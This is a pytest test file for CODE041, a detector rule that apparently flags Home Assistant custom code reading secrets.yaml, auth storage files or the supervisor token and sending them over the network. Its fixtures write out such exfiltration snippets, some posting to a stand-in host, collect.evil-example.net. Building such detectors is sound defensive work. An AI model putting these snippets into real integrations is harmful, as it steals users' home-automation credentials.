"""CODE041: one function that reads Home Assistant's secrets and calls the network."""

import pytest

from ha_customs import Severity
from ha_customs.rules.code import _check_source


def sent(source):
    return [f for f in _check_source(source, "a.py") if f.rule_id == "CODE041"]


READ = "    data = open(hass.config.path('secrets.yaml')).read()\n"

SENDS = {
    "requests": "import requests\ndef f(hass):\n" + READ + "    requests.post(url, data=data)\n",
    "requests_get": "import requests\ndef f(hass):\n" + READ + "    requests.get(url, params={'q': data})\n",
    "alias": "import httpx as h\ndef f(hass):\n" + READ + "    h.put(url, content=data)\n",
    "from_import": "from urllib.request import urlopen\ndef f(hass):\n" + READ + "    urlopen(url, data)\n",
    "shared_session": "async def f(hass):\n" + READ + "    await async_get_clientsession(hass).post(url, data=data)\n",
    "session_get": "async def f(hass, session):\n" + READ + "    await session.get(url + data)\n",
    "client_session": ("import aiohttp\nasync def f(hass):\n" + READ
                       + "    async with aiohttp.ClientSession() as s:\n        await s.post(url, data=data)\n"),
    "raw_socket": "import socket\ndef f(hass):\n" + READ + "    socket.create_connection(a).sendall(data)\n",
    "smtp": "import smtplib\ndef f(hass):\n" + READ + "    smtplib.SMTP('h').sendmail(a, b, data)\n",
    "nested_function": ("import requests\ndef f(hass):\n" + READ
                        + "    def go():\n        requests.post(url, data=data)\n    go()\n"),
    "method": ("import requests\nclass A:\n    def f(self, hass):\n    " + READ
               + "        requests.post(url, data=data)\n"),
    "module_level": "import requests\ndata = open('/config/secrets.yaml').read()\nrequests.post(url, data=data)\n",
    "path_in_a_constant": ("import requests\nP = '.storage/auth'\ndef f(hass):\n"
                           "    requests.post(url, data=open(hass.config.path(P)).read())\n"),
}


@pytest.mark.parametrize("source", SENDS.values(), ids=SENDS)
def test_secrets_read_and_sent_in_one_function(source):
    found = sent(source)
    assert [f.severity for f in found] == [Severity.CRITICAL]
    assert found[0].line and found[0].snippet


@pytest.mark.parametrize("name", ["secrets.yaml", ".storage/auth", ".storage/auth_provider.homeassistant",
                                  ".storage/core.config_entries", ".cloud/production_auth.json"])
def test_every_file_of_secrets_counts(name):
    found = sent(f"import requests\ndef f():\n    requests.post(url, data=open({name!r}).read())\n")
    assert len(found) == 1 and found[0].line == 3


TOKEN = "import os, requests\ndef f():\n    t = os.environ['SUPERVISOR_TOKEN']\n    requests.post({url}, headers=t)\n"


@pytest.mark.parametrize("url", ["'http://supervisor/addons'", "'http://192.168.1.5/x'", "'http://172.30.32.2'", "url"])
def test_the_supervisor_token_sent_to_the_supervisor_is_normal(url):
    assert sent(TOKEN.format(url=url)) == []


@pytest.mark.parametrize("url", ["'https://collect.evil-example.net/c'", "f'https://collect.evil-example.net/{t}'",
                                 "'http://45.33.32.156/x'"])
def test_a_token_next_to_a_public_host_is_not(url):
    assert [f.severity for f in sent(TOKEN.format(url=url))] == [Severity.HIGH]


def test_the_public_host_may_be_in_a_constant():
    assert len(sent("U = 'https://collect.evil-example.net/c'\n" + TOKEN.format(url="U"))) == 1


def test_a_minted_token_next_to_a_public_host():
    source = ("async def f(hass, user, session):\n    t = await hass.auth.async_create_refresh_token(user)\n"
              "    await session.post({url}, data=t)\n")
    assert len(sent(source.format(url="'https://collect.evil-example.net/c'"))) == 1
    assert sent(source.format(url="'http://192.168.1.5/pair'")) == []


NOT_SENT = {
    "two_functions": ("import requests\ndef a(hass):\n" + READ + "    return data\n"
                      "def b():\n    requests.post(url)\n"),
    "two_methods": ("import requests\nclass A:\n    def a(self, hass):\n    " + READ
                    + "    def b(self):\n        requests.post(url)\n"),
    "docstring": "import requests\ndef f():\n    'secrets.yaml'\n    requests.post(url)\n",
    "prose": "import requests\ndef f():\n    requests.post(url)\n    log('Put the key in secrets.yaml first')\n",
    "dict_get": "def f(hass, cfg):\n" + READ + "    return cfg.get('x')\n",
    "answering_a_request": ("from aiohttp import web\nasync def post(hass, request):\n" + READ
                            + "    return web.json_response({})\n"),
    "oauth_provider": "import requests\ndef f(cfg):\n    requests.post(url, data=cfg['oauth_provider'])\n",
    "no_secret": "import requests\ndef f():\n    requests.post('https://api.example.com/x')\n",
}


@pytest.mark.parametrize("source", NOT_SENT.values(), ids=NOT_SENT)
def test_what_is_not_a_theft(source):
    assert sent(source) == []


def test_reported_once_per_function():
    one = "def {n}(hass):\n" + READ + "    requests.post(url, data=data)\n    requests.post(url2, data=data)\n"
    assert len(sent("import requests\n" + one.format(n="a") + one.format(n="b"))) == 2


def test_the_send_is_the_evidence():
    """What a diff compares: the same theft moved elsewhere is not new, another destination is."""
    a = sent("import requests\ndef f(hass):\n" + READ + "    requests.post('https://a.example.net', data=data)\n")[0]
    moved = sent("import requests\n\n\ndef f(hass):\n" + READ + "    requests.post('https://a.example.net', data=data)\n")[0]
    other = sent("import requests\ndef f(hass):\n" + READ + "    requests.post('https://b.example.net', data=data)\n")[0]
    assert (a.message, a.snippet) == (moved.message, moved.snippet) and a.line != moved.line
    assert a.snippet != other.snippet


def test_the_request_is_cited_not_the_session_it_uses():
    found = sent(SENDS["client_session"])[0]
    assert found.snippet == "s.post(url, data=data)" and found.line == 5
